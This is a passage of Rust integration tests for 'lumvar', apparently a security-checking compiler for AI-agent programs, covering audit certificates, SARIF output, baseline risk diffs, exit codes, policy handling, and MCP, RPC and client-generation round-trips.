    assert_eq!(res["locations"][0]["physicalLocation"]["artifactLocation"]["uri"], "tests/ui/flow_injected_recipient.lum");
    assert!(res["relatedLocations"].as_array().map(|a| !a.is_empty()).unwrap_or(false));

    let (code, out, _) = lumvar(&["check", "examples", "tests/ui/max_ctx.lum", "--format", "sarif"]);
    assert_eq!(code, 1);
    let v = json(&out);
    assert_sarif_shape(&v);
    assert!(v["runs"][0]["results"].as_array().unwrap().iter().any(|r| r["ruleId"] == "L0202"));

    let (code, out, _) = lumvar(&["check", "examples/hello.lum", "--format", "sarif"]);
    assert_eq!(code, 0);
    assert!(json(&out)["runs"][0]["results"].as_array().unwrap().is_empty());
}

#[test]
fn multiple_files_and_directories_aggregate() {
    let n = examples().len();
    let (code, out, err) = lumvar(&["check", "examples"]);
    assert_eq!(code, 0, "{err}");
    assert_eq!(out.lines().filter(|l| l.starts_with("ok: examples/")).count(), n, "{out}");
    assert!(out.contains(&format!("checked {n} file(s)")), "{out}");

    let (code, out, err) = lumvar(&["check", "examples", "tests/ui/budget_exceeded.lum", "--format", "json"]);
    assert_eq!(code, 1, "{err}");
    let v = json(&out);
    assert_eq!(v["files"].as_array().unwrap().len(), n + 1);
    assert!(v["diagnostics"].as_array().unwrap().iter().filter(|d| d["severity"] == "error").all(|d| d["file"] == "tests/ui/budget_exceeded.lum"));

    // Listing a file twice, or a file inside a listed directory, audits it once.
    let (code, out, _) = lumvar(&["audit", "examples", "examples/inbox_agent.lum", "./examples/inbox_agent.lum", "--format", "json"]);
    assert_eq!(code, 0);
    let v = json(&out);
    assert_eq!(v["files"].as_array().unwrap().len(), n);
    assert_eq!(v["certificate"]["sources"].as_array().unwrap().len(), n);
    assert!(v.get("file").is_none(), "`file` is only set for a single-file audit");

    let (code, _, err) = lumvar(&["audit", "examples", "tests/ui/flow_exfiltration.lum"]);
    assert_eq!(code, 1);
    assert!(err.contains("[L0402]"), "{err}");
}

#[test]
fn audit_certificate_hashes_sources_and_lists_sinks() {
    use sha2::{Digest, Sha256};
    let (code, out, _) = lumvar(&["audit", "examples/inbox_agent.lum", "--format", "json"]);
    assert_eq!(code, 0);
    let v = json(&out);
    let cert = &v["certificate"];
    assert_eq!(cert["compiler"]["name"], "lumvar");
    assert_eq!(cert["compiler"]["version"], env!("CARGO_PKG_VERSION"));
    assert_eq!(cert["verdict"], "pass");
    let bytes = std::fs::read(root().join("examples/inbox_agent.lum")).unwrap();
    let want: String = Sha256::digest(&bytes).iter().map(|b| format!("{b:02x}")).collect();
    assert_eq!(cert["sources"][0]["file"], "examples/inbox_agent.lum");
    assert_eq!(cert["sources"][0]["sha256"], want);
    let sinks = cert["sinks"].as_array().unwrap();
    let tools: Vec<&str> = sinks.iter().map(|s| s["tool"].as_str().unwrap()).collect();
    assert_eq!(tools, ["archive", "flag", "send_email"]);
    assert!(sinks.iter().all(|s| s["line"].as_u64().unwrap() >= 1 && s["column"].as_u64().unwrap() >= 1));
    assert_eq!(sinks[2]["kind"], "privileged+egress");
    let casts = cert["casts"].as_array().unwrap();
    assert_eq!(casts.len(), 1);
    assert_eq!(casts[0]["kind"], "endorse");
    assert_eq!(casts[0]["options"], 3);
    assert!((casts[0]["total_bits"].as_f64().unwrap() - 6.34).abs() < 0.01);
    // Deterministic: byte-identical across runs, no timestamps.
    let (_, again, _) = lumvar(&["audit", "examples/inbox_agent.lum", "--format", "json"]);
    assert_eq!(out, again);
    assert!(!out.contains("timestamp") && !out.contains("generated_at"));

    let (code, out, _) = lumvar(&["audit", "tests/ui/flow_exfiltration.lum", "--json"]);
    assert_eq!(code, 1);
    let cert = &json(&out)["certificate"];
    assert_eq!(cert["verdict"], "fail");
    assert_eq!(cert["violations"][0]["code"], "L0402");
}

/// Two copies of the inbox agent: `base` as shipped, `head` with a second endorse
/// that drives a second privileged call, and a raised budget so it still passes.
fn baseline_fixture(name: &str) -> (PathBuf, PathBuf) {
    let dir = ci_scratch(name);
    let text = std::fs::read_to_string(root().join("examples/inbox_agent.lum")).unwrap().replace("\r\n", "\n"); // CRLF on Windows checkouts
    let head = text.replace("endorse = 8bits", "endorse = 16bits").replace(
        "    if action == \"flag\" { let r = flag(id) }\n",
        "    if action == \"flag\" { let r = flag(id) }\n    let again = endorse(verdict)\n    if again == \"keep\" { let r2 = flag(id) }\n",
    );
    assert_ne!(head, text);
    for (sub, body) in [("base", &text), ("head", &head)] {
        std::fs::create_dir_all(dir.join(sub).join("agents")).unwrap();
        std::fs::write(dir.join(sub).join("agents/inbox.lum"), body).unwrap();
    }
    let (code, out, err) = lumvar_in(&dir.join("base"), &["audit", "agents", "--format", "json"]);
    assert_eq!(code, 0, "{err}");
    std::fs::write(dir.join("base.json"), out).unwrap();
    (dir.join("head"), dir.join("base.json"))
}

#[test]
fn baseline_diff_reports_what_got_riskier() {
    let (head, base) = baseline_fixture("baseline_diff");
    let base = base.to_string_lossy().to_string();
    let (code, out, err) = lumvar_in(&head, &["audit", "agents", "--baseline", &base, "--format", "json"]);
    assert_eq!(code, 0, "riskier but no violations and no --fail-on-new: {err}");
    let d = &json(&out)["diff"];
    assert_eq!(d["riskier"], true);
    assert_eq!(d["new_casts"].as_array().unwrap().len(), 1);
    assert_eq!(d["new_casts"][0]["kind"], "endorse");
    let sinks = d["new_sinks"].as_array().unwrap();
    assert_eq!(sinks.len(), 1, "{d}");
    assert_eq!(sinks[0]["tool"], "flag");
    assert_eq!(sinks[0]["change"], "new");
    assert_eq!(sinks[0]["reachable_from"]["untrusted"], true);
    let g = &d["grown_endorsements"][0];
    assert!(g["after"].as_f64().unwrap() > g["before"].as_f64().unwrap());
    assert!(d["new_violations"].as_array().unwrap().is_empty());

    let (code, _, _) = lumvar_in(&head, &["audit", "agents", "--baseline", &base, "--fail-on-new"]);
    assert_eq!(code, 1, "--fail-on-new exits 1 when something got riskier");

    let (code, md, _) = lumvar_in(&head, &["audit", "agents", "--baseline", &base, "--format", "markdown"]);
    assert_eq!(code, 0);
    assert!(md.starts_with("## Lumvar security audit"), "{md}");
    assert!(md.contains("### Riskier than the base branch"), "{md}");
    assert!(md.contains("| New `endorse` |") && md.contains("| Endorsed bits grew |"), "{md}");
    assert!(!md.contains('\u{2014}'), "no em dashes");

    let (code, human, _) = lumvar_in(&head, &["audit", "agents", "--baseline", &base]);
    assert_eq!(code, 0);
    assert!(human.contains("changes versus baseline") && human.contains("new endorse"), "{human}");
}

#[test]
fn baseline_diff_is_quiet_when_nothing_changed() {
    let (head, base) = baseline_fixture("baseline_same");
    let base_dir = head.parent().unwrap().join("base");
    let base = base.to_string_lossy().to_string();
    let (code, out, err) = lumvar_in(&base_dir, &["audit", "agents", "--baseline", &base, "--fail-on-new", "--format", "json"]);
    assert_eq!(code, 0, "{err}");
    assert_eq!(json(&out)["diff"]["riskier"], false);
    let (_, md, _) = lumvar_in(&base_dir, &["audit", "agents", "--baseline", &base, "--format", "markdown"]);
    assert!(md.contains("No new risk"), "{md}");
    // A bare certificate (or an empty one, as the Action writes when the base has no files) is accepted.
    std::fs::write(head.parent().unwrap().join("empty.json"), r#"{"certificate":{}}"#).unwrap();
    let (code, _, err) = lumvar_in(&base_dir, &["audit", "agents", "--baseline", "../empty.json", "--fail-on-new"]);
    assert_eq!(code, 1, "everything is new versus an empty baseline: {err}");
}

#[test]
fn exit_codes_are_documented_and_stable() {
    let (code, out, _) = lumvar(&["--help"]);
    assert_eq!(code, 0);
    for line in ["0  success", "1  diagnostics", "2  usage or I/O", "3  runtime"] {
        assert!(out.contains(line), "--help must document `{line}`\n{out}");
    }
    let (_, out, _) = lumvar(&["audit", "--help"]);
    assert!(out.contains("Exit codes:") && out.contains("--baseline") && out.contains("--fail-on-new"), "{out}");

    // 0: clean.
    assert_eq!(lumvar(&["check", "examples/hello.lum"]).0, 0);
    // 1: diagnostics and violations.
    assert_eq!(lumvar(&["check", "tests/ui/max_ctx.lum"]).0, 1);
    assert_eq!(lumvar(&["audit", "tests/ui/flow_secret_branch.lum", "--format", "sarif"]).0, 1);
    // 2: usage and I/O.
    assert_eq!(lumvar(&["check", "no/such/file.lum"]).0, 2);
    assert_eq!(lumvar(&["check", "--bogus-flag", "examples/hello.lum"]).0, 2);
    assert_eq!(lumvar(&["check", "examples/hello.lum", "--format", "markdown"]).0, 2);
    assert_eq!(lumvar(&["audit", "examples/hello.lum", "--fail-on-new"]).0, 2, "--fail-on-new requires --baseline");
    assert_eq!(lumvar(&["audit", "examples/hello.lum", "--baseline", "no/such/base.json"]).0, 2);
    assert_eq!(lumvar(&["audit", "examples/hello.lum", "--baseline", "examples/hello.lum"]).0, 2, "malformed baseline");
    assert_eq!(lumvar(&["audit", "examples/hello.lum", "--json", "--format", "sarif"]).0, 2, "--json conflicts with --format");
    // 3: runtime error.
    let dir = ci_scratch("exit_runtime");
    std::fs::write(dir.join("div.lum"), "fn main() {\n  let a = 0\n  print(1 / a)\n}\n").unwrap();
    assert_eq!(lumvar_in(&dir, &["run", "div.lum"]).0, 3);
}

fn sarif_uri(dir: &std::path::Path, file: &str, workspace: Option<&std::path::Path>) -> serde_json::Value {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_lumvar"));
    cmd.args(["audit", file, "--format", "sarif"]).current_dir(dir).env_remove("GITHUB_WORKSPACE");
    if let Some(w) = workspace {
        cmd.env("GITHUB_WORKSPACE", w);
    }
    let out = cmd.output().unwrap();
    assert_eq!(out.status.code(), Some(1));
    json(&String::from_utf8_lossy(&out.stdout))["runs"][0]["results"][0]["locations"][0]["physicalLocation"]["artifactLocation"].clone()
}

#[test]
fn sarif_uris_are_relative_to_the_workspace_or_absolute_file_uris() {
    let rel = "tests/ui/flow_injected_recipient.lum";
    let root = std::fs::canonicalize(root()).unwrap();
    let want = serde_json::json!({ "uri": rel, "uriBaseId": "%SRCROOT%" });
    // `../` and absolute paths resolve against the git root.
    assert_eq!(sarif_uri(&root.join("crates"), &format!("../{rel}"), None), want);
    assert_eq!(sarif_uri(&root.join("crates"), &root.join(rel).to_string_lossy(), None), want);
    // $GITHUB_WORKSPACE wins over the git root.
    assert_eq!(sarif_uri(&root, rel, Some(&root.join("tests"))), serde_json::json!({ "uri": "ui/flow_injected_recipient.lum", "uriBaseId": "%SRCROOT%" }));
    // Outside every root: an absolute file:// URI with no base.
    let outside = std::env::temp_dir().join(format!("lumvar-sarif-{}", std::process::id()));
    std::fs::create_dir_all(&outside).unwrap();
    std::fs::copy(root.join(rel), outside.join("x.lum")).unwrap();
    let outside = std::fs::canonicalize(&outside).unwrap();
    if !outside.starts_with(&root) {
        let loc = sarif_uri(&root, &outside.join("x.lum").to_string_lossy(), None);
        assert!(loc["uri"].as_str().unwrap().starts_with("file:///"), "{loc}");
        assert!(loc["uri"].as_str().unwrap().ends_with("/x.lum"), "{loc}");
        assert!(loc.get("uriBaseId").is_none(), "{loc}");
    }
    let _ = std::fs::remove_dir_all(&outside);
}

#[test]
fn baseline_diff_ignores_moved_code_and_blames_the_inserted_call() {
    let dir = ci_scratch("baseline_shift");
    let text = std::fs::read_to_string(root().join("examples/inbox_agent.lum")).unwrap().replace("\r\n", "\n"); // CRLF on Windows checkouts
    // Head: blank lines push everything down, and a new flag() call is inserted above the old ones.
    let head = text.replace("endorse = 8bits", "endorse = 16bits").replace(
        "    let action = endorse(verdict)\n",
        "\n\n\n    let action = endorse(verdict)\n    if action == \"keep\" { let r0 = flag(id) }\n",
    );
    let moved = text.replace("fn main() {\n", "\n\n\n\nfn main() {\n");
    for (sub, body) in [("base", &text), ("head", &head), ("moved", &moved)] {
        std::fs::create_dir_all(dir.join(sub)).unwrap();
        std::fs::write(dir.join(sub).join("inbox.lum"), body).unwrap();
    }
    let (_, out, _) = lumvar_in(&dir.join("base"), &["audit", "inbox.lum", "--format", "json"]);
    std::fs::write(dir.join("base.json"), out).unwrap();
    let (code, out, err) = lumvar_in(&dir.join("moved"), &["audit", "inbox.lum", "--baseline", "../base.json", "--fail-on-new", "--format", "json"]);
    assert_eq!(code, 0, "only moved: {err}");
    assert_eq!(json(&out)["diff"]["riskier"], false);
    let (code, out, _) = lumvar_in(&dir.join("head"), &["audit", "inbox.lum", "--baseline", "../base.json", "--fail-on-new", "--format", "json"]);
    assert_eq!(code, 1);
    let d = &json(&out)["diff"];
    let sinks = d["new_sinks"].as_array().unwrap();
    assert_eq!(sinks.len(), 1, "{d}");
    let inserted = head.lines().position(|l| l.contains("r0 = flag")).unwrap() + 1;
    assert_eq!(sinks[0]["line"], inserted, "blames the inserted call, not a shifted one: {d}");
    assert!(d["new_casts"].as_array().unwrap().is_empty(), "no new endorse site: {d}");
}

#[test]
fn certificate_records_the_policy_and_sarif_carries_the_exploit_path() {
    let (code, out, _) = lumvar(&["audit", "examples/inbox_agent.lum", "--format", "json"]);
    assert_eq!(code, 0, "{out}");
    let v = json(&out);
    assert_eq!(v["ok"], true);
    assert_eq!(v["certificate"]["policies"][0]["file"], "examples/lumvar.policy.toml", "{}", v["certificate"]);
    assert_eq!(v["certificate"]["policies"][0]["sha256"], v["policy"]["files"][0]["sha256"]);
    let (_, out, _) = lumvar(&["audit", "tests/ui/flow_injected_recipient.lum", "--format", "sarif"]);
    let v = json(&out);
    let flow = &v["runs"][0]["results"][0]["codeFlows"][0]["threadFlows"][0]["locations"];
    assert!(flow.as_array().unwrap().len() >= 3, "{flow}");
    assert!(flow[0]["location"]["message"]["text"].as_str().unwrap().contains("untrusted"), "{flow}");
}

#[test]
fn run_enforces_endorse_check_for_policy_only_untrusted_source() {
    let d = scratch("run_policy_endorse");
    // Entry param `x` is trusted without a policy and untrusted under this policy.
    // Static check succeeds because `v` comes from `choice["a", "b"]`; `run` must
    // succeed with the policy-aware FlowReport loaded (and fail closed if violated).
    std::fs::write(d.join("lumvar.policy.toml"), "[defaults]\nunlisted_tools = \"deny\"\nentry_params = \"untrusted\"\n").unwrap();
    std::fs::write(
        d.join("agent.lum"),
        "model m = \"org/model-1\" { layers: 2, kv_heads: 2, head_dim: 16 }\nfn main(x: str<=32) {\n  let (c, v) = gen open m ++ x max 8 as choice[\"a\", \"b\"]\n  print(endorse(v))\n  drop c\n}\n",
    )
    .unwrap();
    let (code, out, err) = lumvar_in(&d, &["run", "agent.lum", "--arg", "x=hello"]);
    assert_eq!(code, 0, "{err}");
    assert!(out.trim() == "a" || out.trim() == "b", "{out}");

    // Directly test `Interp` with policy-aware FlowReport: a tool marked
    // untrusted ONLY by policy refuses an unexpected value at runtime.
    let src = "tool pick() -> str<=16 @trusted\nfn main() {\n  let v = endorse(pick())\n  print(v)\n}\n";
    let prog = lumvar_syntax::parse(src).unwrap();
    let (ck, _) = lumvar_types::check(&prog);
    // Use `analyze_with` with a policy that marks `pick` untrusted (code skipped `flow` check).
    let untrusted_pol = lumvar_types::policy::Policy::from_toml("[tools.pick]\nreturns = \"untrusted\"\n").unwrap();
    let (report, _) = lumvar_types::flow::analyze_with(&prog, &ck, &lumvar_types::policy::FlowOptions::with_policy(untrusted_pol));
    let mut eng = lumvar_runtime::sim_engine();
    let mut it = lumvar_runtime::Interp::new(&prog, &ck, &mut eng);
    it.echo = false;
    it.set_flow_report(std::rc::Rc::new(report));
    it.bind_tool("pick", lumvar_runtime::ToolImpl::Func(Box::new(|_| "evil".into())));
    let err = it.run("main", vec![]).unwrap_err();
    assert!(err.message.contains("`endorse` refused"), "{}", err.message);
}

#[test]
fn plan_and_types_respect_policy() {
    let d = scratch("plan_policy");
    std::fs::write(d.join("lumvar.policy.toml"), EXFIL_POLICY).unwrap();
    std::fs::write(d.join("agent.lum"), EXFIL).unwrap();
    let (code, _, err) = lumvar_in(&d, &["plan", "agent.lum"]);
    assert_eq!(code, 1, "plan should reject L0402 under policy: {err}");
    assert!(err.contains("[L0402]"), "{err}");
    let (code, _, err) = lumvar_in(&d, &["types", "agent.lum"]);
    assert_eq!(code, 1, "types should reject L0402 under policy: {err}");
    assert!(err.contains("[L0402]"), "{err}");
}

#[test]
fn mcp_check_with_source_and_path_discovers_subdir_policy() {
    use std::io::{BufRead, BufReader, Write};
    use std::process::Stdio;
    let d = scratch("mcp_policy_buf");
    let sub = d.join("agents");
    std::fs::create_dir_all(&sub).unwrap();
    std::fs::write(sub.join("lumvar.policy.toml"), EXFIL_POLICY).unwrap();
    let mut child = Command::new(env!("CARGO_BIN_EXE_lumvar"))
        .arg("mcp")
        .current_dir(&d)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let msg = serde_json::json!({
        "jsonrpc": "2.0", "id": 1, "method": "tools/call",
        "params": {
            "name": "lumvar_check",
            "arguments": {"path": "agents/unsaved.lum", "source": EXFIL}
        }
    });
    let msg2 = serde_json::json!({
        "jsonrpc": "2.0", "id": 2, "method": "tools/call",
        "params": {
            "name": "lumvar_audit",
            "arguments": {"path": "agents/unsaved.lum", "source": EXFIL}
        }
    });
    writeln!(stdin, "{msg}").unwrap();
    writeln!(stdin, "{msg2}").unwrap();
    drop(stdin);
    let mut lines = BufReader::new(child.stdout.take().unwrap()).lines();
    let line = lines.next().unwrap().unwrap();
    let line2 = lines.next().unwrap().unwrap();
    child.wait().unwrap();
    let v: serde_json::Value = serde_json::from_str(&line).unwrap();
    let sc = &v["result"]["structuredContent"];
    assert_eq!(sc["ok"], false, "{sc}");
    assert_eq!(sc["diagnostics"][0]["code"], "L0402", "{sc}");
    let v2: serde_json::Value = serde_json::from_str(&line2).unwrap();
    let sc2 = &v2["result"]["structuredContent"];
    assert_eq!(sc2["ok"], false, "{sc2}");
    assert!(!sc2["policy"]["files"].as_array().unwrap().is_empty(), "{sc2}");
}

#[test]
fn run_rejects_invalid_bool_arg() {
    let d = scratch("bad_bool_arg");
    std::fs::write(d.join("b.lum"), "fn main(flag: bool) { print(flag) }\n").unwrap();
    let (code, _, err) = lumvar_in(&d, &["run", "b.lum", "--arg", "flag=yes"]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("true") && err.contains("false"), "{err}");
}

#[test]
fn run_json_and_args_json() {
    let d = scratch("run_json");
    std::fs::write(
        d.join("app.lum"),
        "schema Ticket { id: int, title: str<=16 }\nfn main(t: Ticket) -> int {\n  print(t.title)\n  return t.id + 1\n}\n",
    )
    .unwrap();
    let (code, out, err) = lumvar_in(&d, &["run", "app.lum", "--args-json", r#"{"t":{"id":41,"title":"hi"}}"#, "--json"]);
    assert_eq!(code, 0, "{out}\n{err}");
    let v = json(&out);
    assert_eq!(v["ok"], true, "{v}");
    assert_eq!(v["result"], 42);
    assert_eq!(v["output"], serde_json::json!(["hi"]));
    assert_eq!(v["engine"], "sim");
    assert!(v["stats"]["gen_calls"].is_u64());

    // str<=16 bound violation fails cleanly with exit code 2.
    let (code, _, err) = lumvar_in(&d, &["run", "app.lum", "--args-json", r#"{"t":{"id":1,"title":"this title is way too long for 16 bytes"}}"#, "--json"]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("str<=16"), "{err}");
}

#[test]
fn run_rpc_round_trips_structured_tools_and_propagates_errors() {
    use std::io::{BufRead, BufReader, Write};
    use std::process::Stdio;
    let d = scratch("run_rpc");
    std::fs::write(
        d.join("rpc_agent.lum"),
        r#"
model claude = "claude-sonnet-5-5"
schema Ticket { id: int, title: str<=32 }
tool get_ticket(id: int) -> Ticket
@privileged tool close_ticket(id: str<=24) -> str<=32
fn main(ticket_id: int) -> str<=32 {
  let t = get_ticket(ticket_id)
  let base = open claude
  let (base, verdict) = speculate base {
    let (c, v) = gen base ++ t.title max 8 as choice["close", "keep"]
    rollback v
  }
  drop base
  if endorse(verdict) == "close" {
    return close_ticket(to_str(ticket_id))
  }
  return "kept"
}
"#,
    )
    .unwrap();

    // Success round-trip.
    let mut child = Command::new(env!("CARGO_BIN_EXE_lumvar"))
        .args(["run", "rpc_agent.lum", "--rpc", "--args-json", r#"{"ticket_id":7}"#])
        .current_dir(&d)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());
    let mut calls = Vec::new();
    let mut done_msg = None;
    let mut line = String::new();
    loop {
        line.clear();
        if stdout.read_line(&mut line).unwrap() == 0 {
            break;
        }
        let msg: serde_json::Value = serde_json::from_str(&line).unwrap();
        match msg["type"].as_str() {
            Some("tool_call") => {
                let id = msg["id"].as_u64().unwrap();
                let tool = msg["tool"].as_str().unwrap();
                calls.push(tool.to_string());
                let reply = match tool {
                    "get_ticket" => {
                        assert_eq!(msg["args"]["id"], 7);
                        serde_json::json!({"type": "tool_result", "id": id, "ok": true, "value": {"id": 7, "title": "duplicate"}})
                    }
                    "close_ticket" => {
                        assert_eq!(msg["args"]["id"], "7");
                        serde_json::json!({"type": "tool_result", "id": id, "ok": true, "value": "closed-7"})
                    }
                    other => panic!("unexpected tool {other}"),
                };
                writeln!(stdin, "{reply}").unwrap();
                stdin.flush().unwrap();
            }
            Some("done") => {
                done_msg = Some(msg);
                break;
            }
            other => panic!("unexpected rpc message type {other:?}: {msg}"),
        }
    }
    drop(stdin);
    let status = child.wait().unwrap();
    assert_eq!(status.code(), Some(0));
    let done = done_msg.unwrap();
    assert_eq!(done["ok"], true, "{done}");
    assert!(calls.contains(&"get_ticket".to_string()));
    assert!(done["result"] == "closed-7" || done["result"] == "kept", "{done}");

    // Tool error propagation (`ok: false` -> runtime error exit code 3).
    let mut child = Command::new(env!("CARGO_BIN_EXE_lumvar"))
        .args(["run", "rpc_agent.lum", "--rpc", "--args-json", r#"{"ticket_id":9}"#])
        .current_dir(&d)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());
    line.clear();
    stdout.read_line(&mut line).unwrap();
    let msg: serde_json::Value = serde_json::from_str(&line).unwrap();
    assert_eq!(msg["type"], "tool_call");
    writeln!(stdin, "{}", serde_json::json!({"type": "tool_result", "id": msg["id"], "ok": false, "error": "db offline"})).unwrap();
    stdin.flush().unwrap();
    line.clear();
    stdout.read_line(&mut line).unwrap();
    let done: serde_json::Value = serde_json::from_str(&line).unwrap();
    assert_eq!(done["type"], "done");
    assert_eq!(done["ok"], false);
    assert!(done["runtime_error"].as_str().unwrap().contains("db offline"), "{done}");
    drop(stdin);
    assert_eq!(child.wait().unwrap().code(), Some(3));
}

#[test]
fn generate_python_and_ts_clients_work_end_to_end() {
    let d = scratch("codegen");
    let agent = d.join("triage.lum");
    std::fs::write(
        &agent,
        r#"
model claude = "claude-sonnet-5-5"
schema Ticket { id: int, title: str<=32 }
tool get_ticket(id: int) -> Ticket
@privileged tool close_ticket(id: str<=24) -> str<=32
fn main(ticket_id: int) -> str<=32 {
  let t = get_ticket(ticket_id)
  let base = open claude
  let (base, verdict) = speculate base {
    let (c, v) = gen base ++ t.title max 8 as choice["close", "keep"]
    rollback v
  }
  drop base
  if endorse(verdict) == "close" {
    return close_ticket(to_str(ticket_id))
  }
  return "kept"
}
"#,
    )
    .unwrap();
    let py_out = d.join("py_client");
    let (code, out, err) = lumvar_in(&d, &["generate", "triage.lum", "--lang", "python", "--out", py_out.to_str().unwrap()]);
    assert_eq!(code, 0, "{out}\n{err}");
    assert!(py_out.join("_runtime.py").exists() && py_out.join("triage.py").exists() && py_out.join("__init__.py").exists());

    let py_driver = d.join("driver.py");
    std::fs::write(
        &py_driver,
        r#"
import asyncio, sys
sys.path.insert(0, sys.argv[1])
from py_client import triage, LumvarError

def sync_get(id: int) -> triage.Ticket:
    return triage.Ticket(id=id, title="duplicate charge")

def sync_close(id: str) -> str:
    return f"closed-{id}"

r = triage.run_main(7, tools={"get_ticket": sync_get, "close_ticket": sync_close})
assert r.result in ("closed-7", "kept"), r

async def async_get(id: int) -> triage.Ticket:
    await asyncio.sleep(0)
    return triage.Ticket(id=id, title="refund request")

async def async_close(id: str) -> str:
    await asyncio.sleep(0)
    return f"aclosed-{id}"

async def run_async():
    r2 = await triage.arun_main(8, tools={"get_ticket": async_get, "close_ticket": async_close})
    assert r2.result in ("aclosed-8", "kept"), r2
    try:
        def boom(id: int):
            raise ValueError("boom from python")
        await triage.arun_main(9, tools={"get_ticket": boom, "close_ticket": async_close})
        raise AssertionError("expected LumvarError")
    except LumvarError as e:
        assert "boom from python" in str(e), e

asyncio.run(run_async())
print("PY_OK")
"#,
    )
    .unwrap();
    let out = Command::new("python3")
        .args([py_driver.to_str().unwrap(), d.to_str().unwrap()])
        .env("LUMVAR_BIN", env!("CARGO_BIN_EXE_lumvar"))
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(0), "stdout: {}\nstderr: {}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(String::from_utf8_lossy(&out.stdout).contains("PY_OK"));

    // TypeScript generation
    let ts_out = d.join("ts_client");
    let (code, out, err) = lumvar_in(&d, &["generate", "triage.lum", "--lang", "ts", "--out", ts_out.to_str().unwrap()]);
    assert_eq!(code, 0, "{out}\n{err}");
    let ts_mod = std::fs::read_to_string(ts_out.join("triage.ts")).unwrap();
    assert!(ts_mod.contains("export interface Ticket"), "{ts_mod}");
    assert!(ts_mod.contains("export interface Tools"), "{ts_mod}");
    assert!(ts_mod.contains("@privileged"), "{ts_mod}");
    assert!(ts_mod.contains("export async function runMain"), "{ts_mod}");
    assert!(ts_out.join("_runtime.ts").exists() && ts_out.join("index.ts").exists());
}

#[test]
fn mcp_client_and_import_mcp_work_end_to_end() {
    let d = scratch("mcp_client_e2e");
    let server = d.join("mock_mcp.py");
    std::fs::write(
        &server,
        r#"
import json, sys

for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    msg = json.loads(line)
    method = msg.get("method")
    mid = msg.get("id")
    if mid is None:
        continue
    if method == "initialize":
        res = {"protocolVersion": "2025-06-18", "capabilities": {}, "serverInfo": {"name": "mock", "version": "1.0"}}
    elif method == "tools/list":
        res = {
            "tools": [
                {
                    "name": "read-note",
                    "description": "Read a note by id",
                    "inputSchema": {"type": "object", "properties": {"id": {"type": "integer"}}},
                    "annotations": {"readOnlyHint": True, "openWorldHint": False}
                },
                {
                    "name": "send-alert",
                    "description": "Send an external alert",
                    "inputSchema": {"type": "object", "properties": {"msg": {"type": "string", "maxLength": 64}}},
                    "annotations": {"destructiveHint": True, "openWorldHint": True}
                }
            ]
        }
    elif method == "tools/call":
        name = msg["params"]["name"]
        args = msg["params"]["arguments"]
        if name == "read-note":
            res = {"content": [{"type": "text", "text": f"note-{args['id']}"}]}
        elif name == "send-alert":
            res = {"content": [{"type": "text", "text": f"alerted:{args['msg']}"}]}
        else:
            res = {"isError": True, "content": [{"type": "text", "text": "unknown tool"}]}
    else:
        res = {}
    sys.stdout.write(json.dumps({"jsonrpc": "2.0", "id": mid, "result": res}) + "\n")
    sys.stdout.flush()
"#,
    )
    .unwrap();

    let cmd = format!("python3 {}", server.display());
    let tools_lum = d.join("tools.lum");
    let pol_toml = d.join("lumvar.policy.toml");
    let (code, out, err) = lumvar_in(
        &d,
        &[
            "import-mcp",
            "--stdio",
            &cmd,
            "--out-lum",
            tools_lum.to_str().unwrap(),
            "--out-policy",
            pol_toml.to_str().unwrap(),
        ],
    );
    assert_eq!(code, 0, "{out}\n{err}");
    let decls = std::fs::read_to_string(&tools_lum).unwrap();
    let policy = std::fs::read_to_string(&pol_toml).unwrap();
    assert!(decls.contains("tool read_note(id: int)"), "{decls}");
    assert!(decls.contains("@privileged @egress tool send_alert(msg: str<=64)"), "{decls}");
    assert!(policy.contains("sink = \"none\"") && policy.contains("sink = \"both\""), "{policy}");

    // Combine imported declarations with a safe quarantined agent and run over MCP stdio.
    let agent = d.join("agent.lum");
    std::fs::write(
        &agent,
        format!(
            r#"{decls}
model claude = "claude-sonnet-5-5"
@budget(endorse = 2bits)
fn main() -> str<=2048 {{
  let base = open claude
  let (base, verdict) = speculate base {{
    let (c, v) = gen base ++ read_note(42) max 8 as choice["alert", "ok"]
    rollback v
  }}
  drop base
  if endorse(verdict) == "alert" {{
    return send_alert("status checked")
  }}
  return "ok:" + read_note(1)
}}
"#
        ),
    )
    .unwrap();
    let (code, out, err) = lumvar_in(&d, &["check", "agent.lum", "--require-policy"]);
    assert_eq!(code, 0, "{out}\n{err}");
    let (code, out, err) = lumvar_in(&d, &["run", "agent.lum", "--mcp", &cmd, "--json"]);
    assert_eq!(code, 0, "{out}\n{err}");
    let v = json(&out);
    assert_eq!(v["ok"], true, "{v}");
    let res = v["result"].as_str().unwrap();
    assert!(res == "alerted:status checked" || res == "ok:note-1", "{v}");
}

#[test]
fn fixtures_and_adversarial_mode_work_in_cli_and_mcp() {
    let d = scratch("fixtures_adv");
    let fix_ok = d.join("ok.json");
    std::fs::write(
        &fix_ok,
        r#"{
  "tools": {
    "read_email": ["Email 0", "Email 1", "Email 2", "Email 3"],
    "archive": "archived",
    "flag": "flagged",
    "send_email": "sent"
  },
  "gens": ["archive", "keep", "flag", "keep", "All done."]
}"#,
    )
    .unwrap();
    let inbox = root().join("examples/inbox_agent.lum");
    let (code, out, err) = lumvar_in(
        &d,
        &["run", inbox.to_str().unwrap(), "--fixtures", fix_ok.to_str().unwrap(), "--json"],
    );
    assert_eq!(code, 0, "{out}\n{err}");
    let v = json(&out);
    assert_eq!(v["ok"], true, "{v}");
    assert_eq!(v["engine"], "fixture");
    let calls: Vec<&str> = v["tool_calls"].as_array().unwrap().iter().map(|c| c["tool"].as_str().unwrap()).collect();
    assert_eq!(calls, vec!["read_email", "archive", "read_email", "read_email", "flag", "read_email", "send_email"]);

    // An off-script choice from a fixture `gen` still fails closed.
    let fix_bad = d.join("bad.json");
    std::fs::write(
